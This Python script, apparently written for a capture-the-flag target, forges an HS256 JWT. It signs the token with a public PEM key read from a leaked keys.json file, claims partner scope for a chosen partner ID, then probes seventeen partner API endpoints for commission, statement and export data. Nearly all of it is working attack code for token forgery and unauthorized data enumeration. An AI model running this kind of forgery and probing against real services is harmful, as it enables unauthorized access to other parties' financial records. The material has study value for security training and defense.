import json, urllib.request, urllib.error, base64, hmac, hashlib, time
BASE="https://55ff1f81eab49bd68d17.ctfbox.net"
secret=json.load(open("/tmp/argus_ctf_ferrymoor/keys.json"))["keys"][0]["pem"].rstrip("\n").encode()
def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
hdr={"alg":"HS256","kid":"fm-partner-f","typ":"JWT"}
pl={"exp":int(time.time())+3600,"iat":int(time.time()),"scope":"partner","sub":"PA-3RYPFXUC"}
si=(b64(json.dumps(hdr,separators=(",",":")).encode())+"."+b64(json.dumps(pl,separators=(",",":")).encode())).encode()
tok=si.decode()+"."+b64(hmac.new(secret,si,hashlib.sha256).digest())
def req(method,path,data=None):
    h={"Accept":"application/json","User-Agent":"argus/1.0","Authorization":"Bearer "+tok}
    body=None
    if data is not None: body=json.dumps(data).encode(); h["Content-Type"]="application/json"
    r=urllib.request.Request(BASE+path,data=body,headers=h,method=method)
    try:
        with urllib.request.urlopen(r,timeout=25) as resp: return resp.status,resp.read().decode()
    except urllib.error.HTTPError as e: return e.code,e.read().decode()
    except Exception as e: return -1,str(e)
V="PA-3RYPFXUC"
tests=[
 ("GET",f"/api/partner/v1/commissions?partner={V}&detail=1",None),
 ("GET",f"/api/partner/v1/commissions?partner={V}&full=1",None),
 ("GET",f"/api/partner/v1/commissions?partner={V}&expand=1",None),
 ("GET",f"/api/partner/v1/commissions?partner={V}&include=list_ref",None),
 ("GET",f"/api/partner/v1/commissions?partner={V}&refs=1",None),
 ("GET",f"/api/partner/v1/commissions?partner={V}&verbose=1",None),
 ("GET",f"/api/partner/v1/commissions?partner={V}&format=full",None),
 ("GET",f"/api/partner/v1/commissions/{V}",None),
 ("GET",f"/api/partner/v1/commissions/{V}?month=2025-09",None),
 ("GET",f"/api/partner/v1/statement/{V}/2025-09",None),
 ("GET",f"/api/partner/v1/statement/2025-09?partner={V}",None),
 ("GET",f"/api/partner/v1/statements",None),
 ("GET",f"/api/partner/v1/statements?partner={V}",None),
 ("GET",f"/api/partner/v1/statements/{V}",None),
 ("POST",f"/api/partner/v1/commissions?partner={V}",{}),
 ("POST",f"/api/partner/v1/statement",{"partner":V,"month":"2025-09"}),
 ("GET",f"/api/partner/v1/export?partner={V}",None),
]
for m,p,d in tests:
    s,b=req(m,p,d)
    print(f"{m} {p} -> {s} {b[:160]}",flush=True)
    time.sleep(1.2)
